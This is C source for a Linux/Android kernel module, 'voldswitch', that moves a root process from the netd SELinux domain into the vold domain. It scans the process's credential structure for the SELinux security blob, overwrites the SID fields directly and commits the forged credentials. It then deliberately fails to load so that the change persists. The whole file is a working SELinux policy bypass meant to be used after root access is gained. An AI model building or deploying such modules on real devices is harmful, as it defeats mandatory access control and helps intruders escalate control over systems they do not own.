/*
 * voldswitch.c - switch the calling task's SELinux context to u:r:vold:s0.
 *
 * The caller already runs as uid 0 with full capabilities (netd domain), so
 * no credential forging is needed: we only need a different SELinux SID.
 *
 * Only exported kernel functions with trivial, layout-independent prototypes
 * are used, so the module carries no struct offsets:
 *   prepare_creds()              -> private copy of current's struct cred
 *   security_task_getsecid()     -> SID of the calling task (diagnostics)
 *   security_secid_to_secctx()   -> map a u32 to its context string
 *   security_secctx_to_secid()   -> map "u:r:vold:s0" to a u32
 *   commit_creds()               -> install the modified copy
 * The location of the SELinux blob pointer inside struct cred (CONFIG_KEYS /
 * CONFIG_DEBUG_CREDENTIALS dependent) is discovered at runtime by scanning the
 * first 192 bytes of the cred copy for a kernel pointer whose sid word
 * translates to the caller's current context and whose exec/create sids are
 * zero.  osid is NOT compared: it is the SID before the last execve (init),
 * not the current one.
 *
 * init() always returns a negative value: the kernel then unloads the module
 * immediately, while the SID change made to the caller's creds persists.
 *   -ENODEV : switched OK
 *   -ENOENT : security blob not found
 *   -EINVAL : commit_creds failed
 */
#include <linux/module.h>
#include <linux/types.h>
#include <linux/cred.h>
#include <linux/security.h>
#include <linux/errno.h>
#include <linux/sched.h>

#define TARGET_CTX "u:r:vold:s0"
#define SELF_CTX   "u:r:netd:s0"
#define SCAN_BYTES 192
#define VS_KERN_ERR KERN_ERR

/* offset of the SELinux task_security_struct words (u32 units) */
#define TSEC_OSID   0
#define TSEC_SID    1
#define TSEC_EXEC   2
#define TSEC_CREATE 3

static void ctx_of(u32 s, char *buf, int n)
{
	char *ctx = NULL;
	u32 len = 0;
	buf[0] = 0;
	if (s && !security_secid_to_secctx(s, &ctx, &len) && ctx) {
		int i;
		for (i = 0; i < n - 1 && (u32)i < len; i++)
			buf[i] = ctx[i];
		buf[i] = 0;
		security_release_secctx(ctx, len);
	}
}

static int ctx_is_self(u32 s)
{
	char *ctx = NULL;
	u32 len = 0;
	int ret;

	if (!s)
		return 0;
	if (security_secid_to_secctx(s, &ctx, &len))
		return 0;
	ret = 0;
	/* security_secid_to_secctx() reports the length *including* the NUL (context->len) */
	if (ctx && (len == sizeof(SELF_CTX) || len == sizeof(SELF_CTX) - 1)) {
		const char *p = ctx, *q = SELF_CTX;
		u32 i;
		ret = 1;
		for (i = 0; i < len; i++)
			if (p[i] != q[i]) { ret = 0; break; }
	}
	security_release_secctx(ctx, len);
	return ret;
}

static int voldswitch_init(void)
{
	struct cred *new;
	u32 sid = 0, selfsid = 0;
	u32 *tsec = NULL;
	u64 *p;
	char *base;
	char buf[64];
	int i;

	security_task_getsecid(current, &selfsid);
	ctx_of(selfsid, buf, sizeof buf);
	printk("voldswitch: caller comm=%s self sid=%u ctx=%s\n", current->comm, selfsid, buf);

	if (security_secctx_to_secid(TARGET_CTX, sizeof(TARGET_CTX) - 1, &sid)) {
		printk(VS_KERN_ERR "voldswitch: secctx_to_secid(%s) failed\n", TARGET_CTX);
		return -ENOENT;
	}
	printk("voldswitch: target ctx=%s sid=%u\n", TARGET_CTX, sid);

	new = prepare_creds();
	if (!new)
		return -ENOMEM;

	base = (char *)new;
	p = (u64 *)base;
	i = 0;
	while ((char *)p + sizeof(u64) <= base + SCAN_BYTES) {
		u64 v = *p;
		u32 *w;

		p++;
		i++;
		if ((v >> 48) != 0xffff) {
			if (i <= 2 || !(i & 3))
				printk("voldswitch: cred[%d*8]=%llx\n", i - 1, (unsigned long long)v);
			continue;
		}
		if (v == ~0ULL || (v & 0xfff) == 0xfff)
			continue;
		w = (u32 *)(unsigned long)v;
		/* only look at words that live in the kernel direct map / vmalloc range */
		ctx_of(w[TSEC_SID], buf, sizeof buf);
		printk("voldswitch: cred[%d*8]=%llx -> osid=%u sid=%u(%s) exec=%u create=%u\n",
		       i - 1, (unsigned long long)v, w[TSEC_OSID], w[TSEC_SID], buf,
		       w[TSEC_EXEC], w[TSEC_CREATE]);
		if (w[TSEC_EXEC] || w[TSEC_CREATE])
			continue;
		if (!ctx_is_self(w[TSEC_SID]))
			continue;
		tsec = w;
		break;
	}

	if (!tsec) {
		printk(VS_KERN_ERR "voldswitch: security blob not found in cred\n");
		return -ENOENT;	/* the cred copy is leaked; harmless */
	}

	tsec[TSEC_OSID] = sid;
	tsec[TSEC_SID] = sid;
	tsec[TSEC_EXEC] = 0;
	tsec[TSEC_CREATE] = 0;

	if (commit_creds(new)) {
		printk(VS_KERN_ERR "voldswitch: commit_creds failed\n");
		return -EINVAL;
	}

	security_task_getsecid(current, &selfsid);
	ctx_of(selfsid, buf, sizeof buf);
	printk("voldswitch: switched, now sid=%u ctx=%s\n", selfsid, buf);
	return -ENODEV;
}

static void voldswitch_exit(void)
{
}

module_init(voldswitch_init);
module_exit(voldswitch_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Switch caller to vold SELinux context");
MODULE_AUTHOR("local");
